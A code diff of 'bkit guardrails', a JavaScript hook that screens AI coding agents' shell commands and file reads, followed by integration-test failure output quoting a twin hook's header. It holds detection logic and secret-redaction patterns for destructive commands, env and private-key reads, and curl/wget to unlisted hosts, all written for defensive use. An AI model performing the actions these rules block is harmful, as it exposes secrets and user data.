+     else if (row.type === "workflow-done" || row.type === "workflow-failed") status = "ended";
+     if (typeof row.at === "string") lastAt = row.at;
+   }
+   const idle = lastAt ? Date.now() - Date.parse(lastAt) : Infinity;
+   return status === "IN_PROGRESS" && idle < GUARD_LOCK_IDLE_MS;
+ }
+
+ /**
+  * Whether `fid` (or, when null, any feature without its own `.worktrees/{FID}` folder) holds a
+  * live workflow lock in the main checkout.
+  */
+ function guardLockLive(mainRoot, fid) {
+   const plans = path.join(mainRoot, "docs", "plans");
+   let months = [];
+   try {
+     months = fs.readdirSync(plans).filter((m) => GUARD_MONTH_RE.test(m));
+   } catch {
+     // no plans folder: no lock
+   }
+   for (const month of months) {
+     const logs = path.join(plans, month, "logs");
+     let fids = [];
+     try {
+       fids = fid ? [fid] : fs.readdirSync(logs);
+     } catch {
+       // no logs folder in this month
+       continue;
+     }
+     for (const candidate of fids) {
+       // a feature running in its own worktree does not make the main checkout workflow context
+       if (!fid && fs.existsSync(path.join(mainRoot, ".worktrees", candidate))) continue;
+       try {
+         const line = fs.readFileSync(path.join(logs, candidate, ".lock"), "utf-8").trim();
+         const workflow = line.split(/\s+/)[1];
+         if (workflow && guardRunLive(mainRoot, month, candidate, workflow)) return true;
+       } catch {
+         // no lock for this feature
+       }
+     }
+   }
+   return false;
+ }
+
+ /**
+  * `{ mode, location, fid, commonDir, root }` for a call's `{ cwd, root, dirs }`. `mode` is
+  * `managed` (a manage `active` marker exists), `workflow` (the feature's workflow lock is
+  * live; in the main checkout, any feature's) or `chat`. `location` is `main` or `feature`.
+  */
+ function guardContext(ctx) {
+   const start = (ctx && (ctx.cwd || ctx.root)) || process.cwd();
+   try {
+     const info = guardGit(start);
+     if (!info) return guardDefault(start);
+     const mainRoot = path.dirname(info.commonDir);
+     const isMain =
+       path.basename(info.commonDir) === ".git" &&
+       fs.realpathSync(info.top) === fs.realpathSync(mainRoot);
+     const slug = path.basename(info.top);
+     const fid =
+       !isMain && path.basename(path.dirname(info.top)) === ".worktrees" && GUARD_FID_RE.test(slug)
+         ? slug
+         : null;
+     let mode = "chat";
+     if (guardManaged(info.commonDir)) mode = "managed";
+     else if (isMain ? guardLockLive(mainRoot, null) : fid && guardLockLive(mainRoot, fid)) {
+       mode = "workflow";
+     }
+     return {
+       mode,
+       location: isMain ? "main" : "feature",
+       fid,
+       commonDir: info.commonDir,
+       root: info.top,
+     };
+   } catch {
+     // the lookup failed: a chat in a feature worktree, the least restrictive context
+     return guardDefault(start);
+   }
+ }
+
+ /** Runs `git args` in `cwd` without the `GIT_*` overrides; `{ ok, out }`, never throws. */
+ function guardRunGit(cwd, args) {
+   const env = { ...process.env };
+   for (const key of GUARD_GIT_ENV) delete env[key];
+   const run = require("node:child_process").spawnSync("git", args, {
+     cwd,
+     env,
+     encoding: "utf-8",
+     timeout: 2000,
+     stdio: ["ignore", "pipe", "ignore"],
+   });
+   const ok = !run.error && run.status === 0;
+   return { ok, out: ok ? String(run.stdout) : "" };
+ }
+
+ /**
+  * Whether a destructive git command would throw away work: `git status` lists any change in
+  * `paths` (the whole tree when empty). A failed or timed-out check, no repository, and
+  * `flags` holding `-x` or `-X` (a clean that also removes ignored files) count as at risk.
+  */
+ function guardWorkAtRisk(cwd, paths, flags) {
+   if ((flags || []).some((f) => f === "-x" || f === "-X")) return true;
+   const args = ["status", "--porcelain=v1", "--untracked-files=normal"];
+   if (paths && paths.length > 0) args.push("--", ...paths);
+   const run = guardRunGit(cwd, args);
+   if (!run.ok) return true;
+   return run.out.trim() !== "";
+ }
+
+ /** Whether any of the branches `names` holds commits neither merged into HEAD nor on a remote; a failed check counts as at risk. */
+ function guardBranchAtRisk(cwd, names) {
+   return (names || []).some((name) => {
+     if (guardRunGit(cwd, ["merge-base", "--is-ancestor", name, "HEAD"]).ok) return false;
+     const remote = guardRunGit(cwd, ["branch", "-r", "--contains", name]);
+     return !remote.ok || remote.out.trim() === "";
+   });
+ }
+
+ /** `ctx` with its guard context under `guard`, and the work-at-risk checks, bound to the checkout, under `workAtRisk` and `branchAtRisk`. */
+ function withGuardContext(ctx) {
+   const guard = guardContext(ctx);
+   const cwd = (ctx && (ctx.cwd || ctx.root)) || guard.root || process.cwd();
+   return {
+     ...ctx,
+     guard,
+     workAtRisk: (paths, flags) => guardWorkAtRisk(cwd, paths, flags),
+     branchAtRisk: (names) => guardBranchAtRisk(cwd, names),
+   };
+ }
+
+ // --- Antigravity hook contract: identical in bkit's three Antigravity hooks (bkit renders
+ // it from one source); the Claude, Codex, Cursor and OpenCode guardrails hooks also include
+ // it for the hold-once functions (`adviseOnceDelivery`, `AG_RETRY_SUFFIX`). Needs `fs`, `os`,
+ // `path` and `crypto` in scope; the host's own code above declares them.
+ //
+ // Live-verified on the agy CLI: PreToolUse stdin is `{ conversationId, toolCall: { name,
+ // args }, workspacePaths, stepIdx, ... }` — no tool_name / tool_input / session_id / cwd.
+ // Args: IDE/CLI `view_file` AbsolutePath / StartLine / EndLine, `write_to_file` /
+ // `replace_file_content` / `multi_replace_file_content` TargetFile; App 2.0 `read_file`
+ // Path / StartLine / EndLine, `write_file` / `edit_file` Path; `run_command` CommandLine /
+ // Cwd. Stdout is `{ decision, reason }`, and only a `deny`'s reason reaches the model.
+
+ /**
+  * Antigravity's envelope in the Claude-family shape bkit's shared engines read. A payload
+  * already in that shape (a consumer's own matcher, a test) passes through unchanged.
+  */
+ function fromAntigravityPayload(payload) {
+   if (!payload || typeof payload !== "object") return payload;
+   if (!payload.toolCall) {
+     agScheduleGateRetryCleanup(payload);
+     return payload;
+   }
+   const args =
+     payload.toolCall.args && typeof payload.toolCall.args === "object" ? payload.toolCall.args : {};
+   const roots = payload.workspacePaths;
+   const root = Array.isArray(roots) && typeof roots[0] === "string" ? roots[0] : undefined;
+   const out = {
+     tool_name: payload.toolCall.name,
+     tool_input: args,
+     session_id: payload.conversationId,
+     cwd:
+       typeof args.Cwd === "string" && args.Cwd
+         ? args.Cwd
+         : typeof payload.cwd === "string" && payload.cwd
+           ? payload.cwd
+           : root,
+     workspace_roots: Array.isArray(roots) ? roots : [],
+   };
+   agScheduleGateRetryCleanup(out);
+   return out;
+ }
+
+ // Model-written labels that differ between two otherwise identical calls.
+ const AG_LABEL_ARGS = new Set(["toolAction", "toolSummary", "Description", "Instruction"]);
+
+ /** The call's identity: tool name plus its arguments, labels dropped, keys sorted. */
+ function agCallSignature(toolName, input) {
+   const args = input && typeof input === "object" ? input : {};
+   const kept = Object.keys(args)
+     .filter((k) => !AG_LABEL_ARGS.has(k))
+     .sort()
+     .map((k) => [k, args[k]]);
+   return JSON.stringify([toolName, kept]);
+ }
+
+ // One record per (hook, conversation): two hooks on the same call each let its retry through.
+ // Per user: on a temp dir users share (Linux `/tmp`) another user's copy cannot be written.
+ function agRetryFile(hook, sessionId) {
+   const safe =
+     typeof sessionId === "string" ? sessionId.replace(/[^a-zA-Z0-9_-]/g, "_").slice(0, 128) : "";
+   const user = typeof process.getuid === "function" ? `-${process.getuid()}` : "";
+   return path.join(
+     os.tmpdir(),
+     `bkit-antigravity-retry${user}`,
+     `${hook}.${safe || "no-session"}.json`,
+   );
+ }
+
+ /**
+  * Delivers an advisory the only way Antigravity shows one to the model: deny the call
+  * with the advisory as the reason, once. The identical call right after is the agent's
+  * retry and is allowed. Fail-open: a retry-store error allows the call — each call is
+  * its own process, so a deny it cannot record would block every retry.
+  */
+ function adviseOnce(hook, sessionId, signature, advisory) {
+   return adviseOnceDelivery(hook, sessionId, signature, advisory).decision;
+ }
+
+ const AG_RETRY_MAX = 32;
+ const AG_SHA256_HEX = /^[0-9a-f]{64}$/;
+ const AG_LOCK_STALE_MS = 250;
+ const AG_LOCK_WAIT_MS = 750;
+ const AG_LOCK_POLL_MS = 5;
+ const AG_SLEEP_BUF =
+   typeof SharedArrayBuffer === "function" ? new Int32Array(new SharedArrayBuffer(4)) : null;
+ const AG_OPEN_READ_FLAGS =
+   fs.constants.O_RDONLY | (fs.constants.O_NOFOLLOW ?? 0) | (fs.constants.O_NONBLOCK ?? 0);
+ const agHandledDeliveries = new Set();
+
+ function agIsOwnedRegular(st) {
+   if (!st || !st.isFile() || st.isSymbolicLink()) return false;
+   return typeof process.getuid !== "function" || st.uid === process.getuid();
+ }
+
+ function agRemoveOwnedRegular(file, ino) {
+   try {
+     const cur = fs.lstatSync(file, { throwIfNoEntry: false });
+     if (agIsOwnedRegular(cur) && cur.ino === ino) {
+       fs.rmSync(file, { force: true });
+     }
+     return true;
+   } catch {
+     return false;
+   }
+ }
+
+ function agReleaseLock(lock, ino) {
+   try {
+     const cur = fs.lstatSync(lock, { throwIfNoEntry: false });
+     if (cur && cur.ino === ino) fs.rmSync(lock, { force: true });
+     return true;
+   } catch {
+     return false;
+   }
+ }
+
+ function agBreakStaleLock(lock, staleIno) {
+   const brk = `${lock}.break`;
+   let fd;
+   try {
+     fd = fs.openSync(brk, "wx", 0o600);
+   } catch (err) {
+     if (!err || err.code !== "EEXIST") throw err;
+     const bst = fs.lstatSync(brk, { throwIfNoEntry: false });
+     if (bst && Date.now() - bst.mtimeMs >= AG_LOCK_STALE_MS) {
+       agReleaseLock(brk, bst.ino);
+     }
+     return false;
+   }
+   let brkIno = null;
+   try {
+     brkIno = fs.fstatSync(fd).ino;
+   } finally {
+     fs.closeSync(fd);
+   }
+   try {
+     const cur = fs.lstatSync(lock, { throwIfNoEntry: false });
+     if (!cur) return true;
+     if (cur.ino === staleIno && Date.now() - cur.mtimeMs >= AG_LOCK_STALE_MS) {
+       fs.rmSync(lock, { force: true });
+       return true;
+     }
+     return false;
+   } catch {
+     return false;
+   } finally {
+     if (brkIno !== null) agReleaseLock(brk, brkIno);
+   }
+ }
+
+ function agAcquireLock(lock) {
+   const deadline = Date.now() + AG_LOCK_WAIT_MS;
+   for (;;) {
+     try {
+       const fd = fs.openSync(lock, "wx", 0o600);
+       try {
+         return fs.fstatSync(fd).ino;
+       } finally {
+         fs.closeSync(fd);
+       }
+     } catch (err) {
+       if (!err || err.code !== "EEXIST") throw err;
+       const st = fs.lstatSync(lock, { throwIfNoEntry: false });
+       const broke =
+         st && Date.now() - st.mtimeMs >= AG_LOCK_STALE_MS ? agBreakStaleLock(lock, st.ino) : false;
+       if (Date.now() >= deadline) return null;
+       if (!broke && AG_SLEEP_BUF) Atomics.wait(AG_SLEEP_BUF, 0, 0, AG_LOCK_POLL_MS);
+     }
+   }
+ }
+
+ function agWritePendingAtomic(file, digests) {
+   const tmp = `${file}.${process.pid}.${crypto.randomBytes(6).toString("hex")}.tmp`;
+   let tmpIno = null;
+   let renamed = false;
+   try {
+     const fd = fs.openSync(tmp, "wx", 0o600);
+     try {
+       tmpIno = fs.fstatSync(fd).ino;
+       fs.fchmodSync(fd, 0o600);
+       fs.writeFileSync(fd, JSON.stringify(digests), "utf-8");
+     } finally {
+       fs.closeSync(fd);
+     }
+     fs.renameSync(tmp, file);
+     renamed = true;
+   } finally {
+     if (!renamed && tmpIno !== null) agReleaseLock(tmp, tmpIno);
+   }
+ }
+
+ function readPendingDigests(file) {
+   let fd;
+   try {
+     fd = fs.openSync(file, AG_OPEN_READ_FLAGS);
+   } catch (err) {
+     if (err && err.code === "ENOENT") return { digests: [], unlink: false };
+     return { digests: null, unlink: false };
+   }
+   let st;
+   let raw;
+   try {
+     st = fs.fstatSync(fd);
+     if (!agIsOwnedRegular(st)) return { digests: null, unlink: false };
+     raw = fs.readFileSync(fd, "utf-8").trim();
+   } finally {
+     fs.closeSync(fd);
+   }
+   if (!raw) return { digests: [], unlink: false };
+   if (AG_SHA256_HEX.test(raw)) return { digests: [raw], unlink: false };
+   let parsed;
+   try {
+     parsed = JSON.parse(raw);
+   } catch {
+     return { digests: null, unlink: true, ino: st.ino };
+   }
+   return Array.isArray(parsed) &&
+     parsed.every((d) => typeof d === "string" && AG_SHA256_HEX.test(d))
+     ? { digests: parsed, unlink: false }
+     : { digests: null, unlink: true, ino: st.ino };
+ }
+
+ function agConsumePendingDigest(hook, sessionId, signature) {
+   const file = agRetryFile(hook, sessionId);
+   const lock = `${file}.lock`;
+   const digest = crypto.createHash("sha256").update(signature).digest("hex");
+   let lockIno = null;
+   try {
+     if (!fs.lstatSync(file, { throwIfNoEntry: false })) return false;
+     lockIno = agAcquireLock(lock);
+     if (lockIno === null) return false;
+     const state = readPendingDigests(file);
+     if (!state.digests) {
+       if (state.unlink) agRemoveOwnedRegular(file, state.ino);
+       return false;
+     }
+     if (!state.digests.includes(digest)) return false;
+     const remaining = state.digests.filter((d) => d !== digest);
+     if (remaining.length === 0) fs.rmSync(file, { force: true });
+     else agWritePendingAtomic(file, remaining);
+     return true;
+   } catch {
+     return false;
+   } finally {
+     if (lockIno !== null) agReleaseLock(lock, lockIno);
+   }
+ }
+
+ const agScheduledCleanups = new Set();
+
+ function agScheduleGateRetryCleanup(p) {
+   if (
+     typeof EDIT_TOOLS === "undefined" ||
+     !p ||
+     !EDIT_TOOLS.has(p.tool_name) ||
+     typeof queueMicrotask !== "function"
+   ) {
+     return;
+   }
+   const sid =
+     typeof dedupKey === "function"
+       ? dedupKey(p.session_id, p.agent_id)
+       : typeof p.session_id === "string"
+         ? p.session_id
+         : "no-session";
+   const sig = agCallSignature(p.tool_name, p.tool_input || {});
+   const key = `gateguard:${sid}:${sig}`;
+   if (agScheduledCleanups.has(key)) return;
+   agScheduledCleanups.add(key);
+   queueMicrotask(() => {
+     agScheduledCleanups.delete(key);
+     if (agHandledDeliveries.delete(key)) return;
+     agConsumePendingDigest("gateguard", sid, sig);
+   });
+ }
+
+ /**
+  * `adviseOnce` with its transport outcome: `{ decision, delivered, retried, storeError }`.
+  * `delivered` is true only when the call was denied with the advisory as the reason.
+  * `retried` is true only when an identical earlier call was held, so this call is its
+  * retry. An unusable retry store returns the bare allow with `storeError` true. Either
+  * allow has `delivered` false, so the caller leaves the advised targets unacknowledged.
+  */
+ function adviseOnceDelivery(hook, sessionId, signature, advisory) {
+   const allowed = (retried, storeError) => ({
+     decision: { decision: "allow" },
+     delivered: false,
+     retried,
+     storeError,
+   });
+   agHandledDeliveries.add(`${hook}:${sessionId}:${signature}`);
+   const file = agRetryFile(hook, sessionId);
+   const lock = `${file}.lock`;
+   // One-way digests of pending call signatures: the retry store is in OS temp and has
+   // no TTL, so no tool argument (a shell command line with an inline secret, a file path)
+   // may rest on disk in cleartext.
+   const digest = crypto.createHash("sha256").update(signature).digest("hex");
+   let lockIno = null;
+   try {
+     fs.mkdirSync(path.dirname(file), { recursive: true });
+     lockIno = agAcquireLock(lock);
+     if (lockIno === null) return allowed(false, true);
+     const state = readPendingDigests(file);
+     if (!state.digests) {
+       if (state.unlink) agRemoveOwnedRegular(file, state.ino);
+       return allowed(false, true);
+     }
+     const pending = state.digests;
+     if (pending.includes(digest)) {
+       const remaining = pending.filter((d) => d !== digest);
+       if (remaining.length === 0) fs.rmSync(file, { force: true });
+       else agWritePendingAtomic(file, remaining);
+       return allowed(true, false);
+     }
+     agWritePendingAtomic(file, [...pending, digest].slice(-AG_RETRY_MAX));
+   } catch {
+     return allowed(false, true);
+   } finally {
+     if (lockIno !== null) agReleaseLock(lock, lockIno);
+   }
+   return {
+     decision: {
+       decision: "deny",
+       reason: `${advisory}${AG_RETRY_SUFFIX}`,
+     },
+     delivered: true,
+     retried: false,
+     storeError: false,
+   };
+ }
+
+ const AG_RETRY_SUFFIX =
+   "\nThis call was held once so you see this advisory. Repeat the same call to proceed.";
+
+ // --- Guard retry log: shared across all five guardrails hooks (bkit renders it from one
+ // source). Holds a refused command once through `adviseOnceDelivery` (`antigravity-hook.js`)
+ // and logs each identical retry privately under the git common dir. Needs `fs` and `path`
+ // from the host and `guardContext`'s result (`guardrails-context.js`). Never writes a
+ // tracked file, and a failed write never blocks the retry.
+
+ const RETRY_COMMAND_CHARS = 300;
+ const RETRY_SECRET_NAME = /TOKEN|SECRET|KEY|PASSWORD|PASSWD|PWD|CREDENTIAL|AUTH/i;
+ const RETRY_REDACTIONS = [
+   [/([a-z][a-z0-9+.-]*:\/\/)[^\s@]+@/gi, "$1[redacted]@"],
+   [/(Bearer\s+)[^\s'"]+/gi, "$1[redacted]"],
+   [/\b(?:gh[pousr]_|github_pat_)[A-Za-z0-9_]{20,}/g, "[redacted]"],
+   [/\bsk-[A-Za-z0-9_-]{16,}/g, "[redacted]"],
+   [/\b[0-9a-fA-F]{32,}\b/g, "[redacted]"],
+   [/\b[A-Za-z0-9_-]{40,}\b/g, "[redacted]"],
+ ];
+
+ /** `command` with secrets replaced by `[redacted]`, cut to 300 characters. */
+ function redactCommand(command) {
+   let out = String(command || "");
+   for (const [pattern, replacement] of RETRY_REDACTIONS) out = out.replace(pattern, replacement);
+   out = out.replace(/\b([A-Za-z_][A-Za-z0-9_]*)=("[^"]*"|'[^']*'|\S+)/g, (whole, name) =>
+     /^[A-Z][A-Z0-9_]*$/.test(name) || RETRY_SECRET_NAME.test(name) ? `${name}=[redacted]` : whole,
+   );
+   return Array.from(out).slice(0, RETRY_COMMAND_CHARS).join("");
+ }
+
+ /** Appends `line` to `file` in one write, creating its folder `0700` and the file `0600`. */
+ function retryAppend(file, line) {
+   fs.mkdirSync(path.dirname(file), { recursive: true, mode: 0o700 });
+   const flags =
+     fs.constants.O_WRONLY |
+     fs.constants.O_APPEND |
+     fs.constants.O_CREAT |
+     (fs.constants.O_NOFOLLOW ?? 0);
+   const fd = fs.openSync(file, flags, 0o600);
+   try {
+     fs.writeSync(fd, line);
+   } finally {
+     fs.closeSync(fd);
+   }
+ }
+
+ /** The manage run folders under `outbox` that hold an `active` marker. */
+ function retryManagedDirs(outbox) {
+   const root = path.join(outbox, "manage");
+   let parents = [];
+   try {
+     parents = fs.readdirSync(root);
+   } catch {
+     // no manage folder: no run to tell
+   }
+   return parents
+     .map((parent) => path.join(root, parent))
+     .filter((dir) => fs.lstatSync(path.join(dir, "active"), { throwIfNoEntry: false }));
+ }
+
+ /**
+  * Logs one retry: a line in `<git-common>/bkit-outbox/guard/retries.jsonl`, and in each
+  * active manage run's `inbox.jsonl`. `entry` is `{ host, session, agent, cwd, fid, rule,
+  * command, hold? }`. Returns `{ logged: true }`, `{ logged: false, skipped: true }` outside a
+  * git repository (no log to write), or `{ logged: false, problem }` when the write failed.
+  */
+ function logRetry(entry, guard) {
+   try {
+     if (!guard || !guard.commonDir) return { logged: false, skipped: true };
+     const at = new Date().toISOString();
+     const command = redactCommand(entry.command);
+     const row = { at, ...entry, command };
+     const outbox = path.join(guard.commonDir, "bkit-outbox");
+     retryAppend(path.join(outbox, "guard", "retries.jsonl"), `${JSON.stringify(row)}\n`);
+     for (const dir of retryManagedDirs(outbox)) {
+       const inbox = {
+         at,
+         worker: entry.agent || entry.session,
+         fid: entry.fid,
+         line: `guard retry ${entry.rule}: ${command}`,
+       };
+       retryAppend(path.join(dir, "inbox.jsonl"), `${JSON.stringify(inbox)}\n`);
+     }
+     return { logged: true };
+   } catch (err) {
+     // the log is a record, never a gate: the retry runs without it
+     return { logged: false, problem: String((err && err.message) || err) };
+   }
+ }
+
+ /**
+  * Refuses a command once, then runs its identical retry and logs it. Returns
+  * `{ allow, reason }`: `allow` false with `text` as the reason on the first call; on the
+  * retry `allow` true, with a note in `reason` when the log write failed. An unusable
+  * hold-once store lets the call run and logs it with `hold: "store-error"`.
+  */
+ function holdOrRetry(hook, key, signature, text, entry, guard) {
+   const held = adviseOnceDelivery(hook, key, signature, text);
+   if (held.delivered) return { allow: false, reason: held.decision.reason };
+   const hold = held.retried ? "retried" : "store-error";
+   const logged = logRetry({ ...entry, hold }, guard);
+   if (logged.logged || logged.skipped) return { allow: true, reason: "" };
+   return { allow: true, reason: `bkit guardrails: retry not logged (${logged.problem})` };
+ }
+
+ if (typeof lexShell !== "function") {
+   throw new Error("bkit: unrendered hook template");
+ }
+
+ function allow() {
+   return { permission: "allow" };
+ }
+
+ function ask(userMessage, agentMessage) {
+   return {
+     permission: "ask",
+     user_message: userMessage,
+     agent_message: agentMessage ?? userMessage,
+   };
+ }
+
+ function deny(userMessage, agentMessage) {
+   return {
+     permission: "deny",
+     user_message: userMessage,
+     agent_message: agentMessage ?? userMessage,
+   };
+ }
+
+ /**
+  * @param {string} cmd
+  * @param {{ cwd?: string, root?: string, dirs: string[] }} ctx the call's directories (`hookContext`)
+  */
+ function decideShell(cmd, hookCtx, session) {
+   const c = cmd.trim();
+   const ctx = withGuardContext(hookCtx);
+   const v = classifyShell(c, "cursor", ctx);
+   if (!v) return allow();
+   const advice = composeAdvice(v, "cursor", ADVICE_BUDGETS.cursor, {
+     command: c,
+     ctx,
+     session,
+     reserve: adviceSize(AG_RETRY_SUFFIX, ADVICE_BUDGETS.cursor.unit),
+   });
+   if (v.tier === "refuse-once") {
+     const held = holdOrRetry(
+       "guardrails",
+       session,
+       JSON.stringify([ctx.cwd || "", c]),
+       advice.text,
+       { host: "cursor", session, cwd: ctx.cwd, fid: ctx.guard.fid, rule: v.id, command: c },
+       ctx.guard,
+     );
+     if (held.allow) return held.reason ? { permission: "allow", agent_message: held.reason } : allow();
+     acknowledgeSelected(advice.selected);
+     return deny(held.reason);
+   }
+   acknowledgeSelected(advice.selected);
+   switch (v.tier) {
+     case "deny":
+       return deny(`Blocked: ${v.what} is denied by bkit Cursor guardrails.`, advice.text);
+     case "ask":
+       return ask(
+         `bkit Cursor guardrails: confirm this production command (${v.what}).`,
+         advice.text,
+       );
+     default:
+       // Shell-as-edit-channel: ADVISORY, never a block — allow plus an `agent_message`
+       // naming the edited paths.
+       return { permission: "allow", agent_message: advice.text };
+   }
+ }
+
+ /**
+  * @param {string} filePath
+  * @param {{ cwd?: string, root?: string, dirs: string[] }} hookCtx the call's directories (`hookContext`)
+  * @param {string | undefined} session
+  */
+ function decideRead(filePath, hookCtx, session) {
+   const v = classifyRead(filePath);
+   if (!v) return allow();
+   const read = readVerdict(v, "cursor", { hookCtx, session });
+   if (!read.allow) return deny(read.reason);
+   return read.reason ? { permission: "allow", agent_message: read.reason } : allow();
+ }
+
+ /**
+  * Entry point — pure. Takes the parsed hook payload, returns a decision object
+  * `{ permission, user_message?, agent_message? }`, or `null` when bkit has no
+  * opinion on this call (the caller decides what a no-opinion result means).
+  */
+ function bkitGuardrails(payload) {
+   // beforeShellExecution: { command, cwd, workspace_roots }
+   if (
+     typeof payload.command === "string" &&
+     payload.tool_name == null &&
+     payload.tool_input == null
+   ) {
+     return decideShell(
+       payload.command,
+       hookContext(payload),
+       payload.session_id || payload.conversation_id,
+     );
+   }
+
+   // preToolUse Read/TabRead: { tool_name, tool_input: { path|file_path|target_file|... } }
+   const tool = String(payload.tool_name || payload.toolName || "");
+   if (/^(Read|TabRead)$/i.test(tool) || payload.hook_event_name === "beforeReadFile") {
+     const input = payload.tool_input || payload.toolInput || payload;
+     const filePath =
+       input.path ||
+       input.file_path ||
+       input.filePath ||
+       input.target_file ||
+       input.targetFile ||
+       "";
+     return decideRead(
+       String(filePath),
+       hookContext(payload),
+       payload.session_id || payload.conversation_id,
+     );
+   }
+
+   // beforeReadFile may put path at top level
+   if (typeof payload.path === "string" && !payload.command) {
+     return decideRead(
+       payload.path,
+       hookContext(payload),
+       payload.session_id || payload.conversation_id,
+     );
+   }
+
+   return null;
+ }
+
+ // bkit:end
+
+ // --- driver (yours) ---------------------------------------------------------
+ // Reads stdin, calls into the managed block, and emits EXACTLY ONE JSON document.
+ // Add your own gates here: inspect the payload, and either return your own
+ // decision or defer to bkit's. Cursor discards the whole hook's output if two
+ // emitters both write to stdout.
+
+ function emit(decision) {
+   process.stdout.write(JSON.stringify(decision) + "\n");
+ }
+
+ function main() {
+   const raw = fs.readFileSync(0, "utf8").trim();
+   if (!raw) return emit({ permission: "allow" });
+
+   const payload = JSON.parse(raw);
+   const decision = bkitGuardrails(payload);
+
+   emit(decision ?? { permission: "allow" });
+ }
+
+ try {
+   main();
+ } catch {
+   emit({ permission: "allow" });
+ }
+

 ❯ mirrorOf .bkit/core/engine/audits/hooks/guardrails-cursor.integration.test.ts:1172:83
    1170|     // the template carries the default-branch token in its production…
    1171|     // renders it with the branch it resolves for this repository
    1172|     expect(readTemplate(template), `${template} carries no DEFAULT_BRA…
       |                                                                                   ^
    1173|       "{{DEFAULT_BRANCH}}",
    1174|     );
 ❯ .bkit/core/engine/audits/hooks/guardrails-cursor.integration.test.ts:1199:21

⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯[2/5]⎯

 FAIL  .bkit/core/engine/audits/hooks/guardrails-cursor.integration.test.ts > T6 — guardrails.cjs installed mirror is its rendered template > claude: mirror matches its template
AssertionError: .bkit/core/.claude/hooks/bkit-guardrails.cjs carries no DEFAULT_BRANCH token: expected '#!/usr/bin/env node\n// bkit-guardrai…' to contain '{{DEFAULT_BRANCH}}'

- Expected
+ Received

- {{DEFAULT_BRANCH}}
+ #!/usr/bin/env node
+ // bkit-guardrails.cjs — bkit shell deny, ask, secret and advisory gates (Claude Code).
+ //
+ // Twin of `.cursor/hooks/bkit-guardrails.cjs` and `.codex/hooks/bkit-guardrails.cjs`: bkit
+ // generates the same shell parser and `classifyShell` tiers into all of them at install.
+ // Wired from `.claude/settings.json` → PreToolUse, matcher `Bash|Read`.
+ //
+ // SCOPE — the shell checks a command-PREFIX permission table cannot express:
+ //
+ //   1. DENY, ASK AND SECRET TIERS. Destructive commands, privileged wrappers and shell
+ //      reads of `.env` or private-key files are evaluated through `classifyShell`, read
+ //      through wrappers (`env -u FOO`, `timeout 30`) and subshells (`bash -c`), and
+ //      ignored when they only appear inside quotes.
+ //   2. URL HOSTS. `Bash(curl:*)` matches a prefix, never a URL host. This hook flags a
+ //      curl / wget whose URL host is off the network allowlist.
+ //   3. SHELL-AS-EDIT-CHANNEL. `sed -i` and redirection into a source file bypass every
+ //      pre-edit gate (GateGuard only sees Edit/Write/MultiEdit). Detection parses the
+ //      target path.
+ //   4. READ TOOL. A `Read` of a private-key file is denied every time, one of an env or
+ //      secrets file once.
+ //
+ // VERDICTS — prints `permissionDecision: "deny"` for deny-tier commands and for the first
+ // call of a refuse-once command (its identical retry in the same session prints nothing),
+ // `permissionDecision: "ask"` for the production tier, and `additionalContext` for
+ // shell-edit advisories, then exits 0.
+ //
+ // CONTRACT — do not regress:
+ //   - FAIL OPEN: one top-level catch swallows runtime payload errors and exits 0.
+ //   - DENY AND ASK ARE REAL: `{ verdict: "deny" | "ask" }` emits `permissionDecision`.
+ //   - PURE ENGINE: everything between the markers is a decision engine only — no stdin
+ //     read, no stdout write. Add your own gates in the driver below the block.
+ //
+ // OWNERSHIP: everything between the markers is bkit-managed and overwritten on every
+ // `bkit install` / `bkit upgrade`.
+
+ "use strict";
+
+ // bkit:start
+
+ // {{BKIT_MANAGED_MARKER}}
+
+ const fs = require("node:fs");
+ const os = require("node:os");
+ const path = require("node:path");
+ const crypto = require("node:crypto");
+
+ // --- Shared advice budgets and guardrails text composer: spliced into every GateGuard and
+ // guardrails hook so OpenCode's shell plugin carries no file-edit checklists.
+
+ // Conservative per-host output budgets for delivered advice (reviewed under decision
+ // `787-conservative-host-advisory-budgets`; complete-block visibility is unverified).
+ const ADVICE_BUDGETS = {
+   claude: { limit: 8000, unit: "chars" },
+   codex: { limit: 2000, unit: "bytes" },
+   cursor: { limit: 2000, unit: "bytes" },
+   antigravity: { limit: 2000, unit: "bytes" },
+   opencode: { limit: 8000, unit: "chars" },
+ };
+
+ function adviceSize(text, unit) {
+   return unit === "bytes" ? Buffer.byteLength(text, "utf-8") : text.length;
+ }
+
+ // The name each host's guardrails advice carries in its deny line.
+ const ADVICE_HOST_LABELS = {
+   claude: "Claude Code",
+   codex: "Codex",
+   cursor: "Cursor",
+   antigravity: "Antigravity",
+   opencode: "OpenCode",
+ };
+ // The most characters of a command the advice echoes back.
+ const ADVICE_COMMAND_CHARS = 300;
+
+ // `command` cut to `ADVICE_COMMAND_CHARS` whole characters, marked when cut.
+ function adviceCommand(command) {
+   const chars = Array.from(String(command || ""));
+   if (chars.length <= ADVICE_COMMAND_CHARS) return chars.join("");
+   return `${chars.slice(0, ADVICE_COMMAND_CHARS).join("")} [cut]`;
+ }
+
+ // The guardrails advice for one shell verdict (`classifyShell`): one text for every host
+ // apart from the host name in the deny line. `budget` is the host's `ADVICE_BUDGETS` entry;
+ // `call` is `{ command, ctx, session, agent, reserve }`, where `reserve` is the size of any
+ // text the host adds after the advice. Returns `{ text, selected }`: `selected` are the
+ // per-file blocks in the text, acknowledged by the caller when `selectAdvice` is spliced in.
+ function composeAdvice(v, host, budget, call = {}) {
+   const label = ADVICE_HOST_LABELS[host] || host;
+   const shown = adviceCommand(call.command);
+   switch (v.tier) {
+     case "deny":
+       return {
+         text: `Blocked by bkit ${label} guardrails: ${v.what}. ${v.fix}${v.table === "hard" ? ` Rule ${v.id}: repeating the call does not run it.` : ""}`,
+         selected: [],
+       };
+     case "ask":
+       return {
+         text: `bkit guardrails: this is a production command (${v.what}). The rule is in .agents/rules.md § Git, CI & Merges.\nIf the user did not ask for this exact command, NEVER run it.\nCommand: ${shown}`,
+         selected: [],
+       };
+     case "refuse-once":
+       if (v.kind === "secret") {
+         return {
+           text: `bkit guardrails: this command reads ${v.path}, an env, secrets or private-key file, which may expose secrets.\nNEVER print secret values.\nPrefer direnv or documented non-secret examples.\nCommand: ${shown}`,
+           selected: [],
+         };
+       }
+       if (v.kind !== "fetch") {
+         return {
+           text: `bkit guardrails: this command is refused once (${v.what}). The rule is in .agents/rules.md § Git, CI & Merges.\nIf the user did not ask for this exact command, NEVER run it.\nAn identical retry in this session runs and is logged for review.\nCommand: ${shown}`,
+           selected: [],
+         };
